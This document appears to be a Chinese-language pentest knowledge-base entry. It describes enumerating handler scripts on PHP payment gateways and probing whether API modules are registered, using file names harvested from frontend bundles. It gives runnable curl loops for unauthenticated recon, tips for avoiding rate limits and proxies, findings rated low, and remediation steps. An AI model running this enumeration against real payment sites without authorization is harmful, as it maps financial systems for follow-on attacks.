# /paymentGateway/ 处理器脚本存在性 oracle + module 三态注册判定

## 0. 适用条件
- 目标为 PHP 支付网关/收单站，前端 SPA 的 bundle 内联形如 `/paymentGateway/<name>.php` 的字符串常量。
- Web 服务器（Caddy/nginx/Apache）对该目录**不做目录列举**，但单文件具名可访问；未使用 `try_files ... /index.php` 之类会兜底到 200 的规则。
- 零账号、零 Cookie、零 token；只需能 HTTPS 到达（SNI=站点域名）。
- **必须直连**：`curl --noproxy '*'`（本类目标被中间代理 TLS 中断/改写会产生全阴性）；串行 ≥2s，禁并发。

## 1. Step 0：零请求提取脚本名（不要字典猜）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" "https://<TARGET>/" -o idx.html
# 找到主 bundle（Vite/Webpack 命名）
grep -oE 'src="[^"]+\.js"|href="[^"]+\.js"' idx.html
curl -sS --noproxy '*' -A "$UA" "https://<TARGET>/<path>/app.js" -o app.js
grep -oE '/paymentGateway/[A-Za-z0-9_]+' app.js | sort -u > names.txt
```
关键分类（决定后续打哪个入口）：
- **全小写处理器名**（如 `vgrouppay`、`kingpay`、`mymatepay`）→ 是静态脚本，试 `<name>.php`。
- **PascalCase 语义名**（`createXxx`、`getXxxBanks`、`getXxxAddress`、`getXxxCoins`）→ 是 module 名，`.php` 形式通常 404，应走 `/api/v1/index.php`。

## 2. Step 1：先校准基线（判定的全部依据）
```bash
# 2a) 阴性基线：随机名必须 404 + 固定错误体
for n in zzqxnope zzqxrandomabc zzqx123 qqqqqzzz; do
  curl -sS --noproxy '*' -A "$UA" -o /dev/null \
    -w "$n %{http_code}|%{size_download}\n" "https://<TARGET>/paymentGateway/$n.php"
done
# 期望 404|16（本例错误体为 "File not found."）
# 2b) 阳性基线：已知真实脚本
curl -sS --noproxy '*' -A "$UA" -o /dev/null \
  -w '%{http_code}|%{size_download}\n' "https://<TARGET>/paymentGateway/vgrouppay.php"
# 期望 200|0
```
判据：**具名 200|0，随机名 404|16**。如果随机名也 200，说明是 catch-all 软 404，本结论不成立。

## 3. Step 2：批量枚举（只读，串行）
```bash
while read n; do
  case "$n" in *[A-Z]*) continue;; esac        # 跳过 PascalCase module 名
  printf '%s ' "$n"
  curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}|%{size_download}\n' \
    "https://<TARGET>/paymentGateway/$n.php"
  sleep 2
done < names.txt | tee gw_exists.log
# 统计：awk -F'[ |]' '$2==200 && $3==0' gw_exists.log | wc -l
```

## 4. Step 3：参数面首测（区分「空脚本」与「需要正确参数」）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST "https://<TARGET>/paymentGateway/<name>.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'amount=10&brand=<Brand>&merchantId=<MID>' \
  -o body.bin -w '%{http_code}|%{size_download}\n'
```
`200|0` 说明脚本需要**正确参数名**才进入业务分支，当前未取得任何数据。要续打，从对应前端视图/chunk 里抓它实际提交的字段名与加密信封，不要用通用字段硬猜。

## 5. Step 4：module 三态注册判定（独立面，别与脚本混用）
```bash
curl -sS --noproxy '*' -A "$UA" -X POST "https://<TARGET>/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'module=/paymentGateway/<ModuleName>&merchantId=<MID>' \
  -w '\n%{http_code}|%{size_download}\n'
```
| 回执 | 含义 |
|---|---|
| `{"status":"ERROR","data":{"message":"Invalid Access!"}}` ~108B | module 已注册，鉴权前置拦截 |
| `{"status":"ERROR","data":{"message":"Invalid Action!"}}` ~108B | module 未注册 |
| `{"status":"SUCCESS",...}` + 业务 data | **免鉴权放行 → 升级信号，立即转写面测试** |

同时跑两条基线校准（缺一不可）：随机 module `/zzqxNope/zzqxNope` 应 `Invalid Action!`；已知受保护 module `/users/getCredit` 应 `Invalid Access!`。完整三态方法论见 kb#1334。

## 6. 判据与边界（别夸大）
- 本条只证明：**547 个真实处理器文件存在 + 17 个此前未登记的 module 名及其注册状态**。
- 空参 GET/POST 全部 `200/0B`：**未回显源码、配置、错误或业务数据**；8 个已注册建单 module 一律 `Invalid Access!`，**未发生鉴权绕过**。
- 空参无法区分「模块本身无鉴权」与「鉴权先拦」——`Invalid Access!` 只说明有门，不代表门后可打。
- 定级 low；真实价值是暴露面地图与后续报文测绘的精确入口清单（`get*Banks/get*Address/get*Coins` 这类读语义名尤其值得优先试）。

## 7. 常见失败原因
| 现象 | 原因/处理 |
|---|---|
| 全部 000 / TLS EOF / 响应被改写 | 走了本机或平台 mitm 代理；加 `--noproxy '*'`，必要时 `--resolve <host>:443:<origin_ip>` |
| 随机名也 200 | 服务器 catch-all / 软 404，oracle 不成立，改用响应体差异或换路径 |
| `createXxx.php` 全 404 | 那是 module 名不是文件名；改走 `/api/v1/index.php` + `module=` |
| 全 404 但前端明明引用 | 名单来自旧 build，脚本已下线；重新从当前 bundle 提取 |
| 429 / 连接重置 | 并发过高；串行 ≥2s，单 IP 单线程 |
| 所有 module 都 `Invalid Action!` | module 名大小写/前导斜杠不对；从 bundle 里原样取 |

## 8. 修复
1. 生产 docroot 移除未使用的支付处理器脚本；只保留实际在用的回调入口。
2. 对 `/paymentGateway/` 做前缀级 deny（`location ~ ^/paymentGateway/ { deny all; }`），仅有回调需求的路径按来源 IP 白名单放行。
3. 前端不要内联全量脚本名清单（构建期按需分包/服务端下发）。
4. 网关在路由分发前统一鉴权，避免用 `Invalid Action!` vs `Invalid Access!` 泄露「模块是否存在」的语义差分。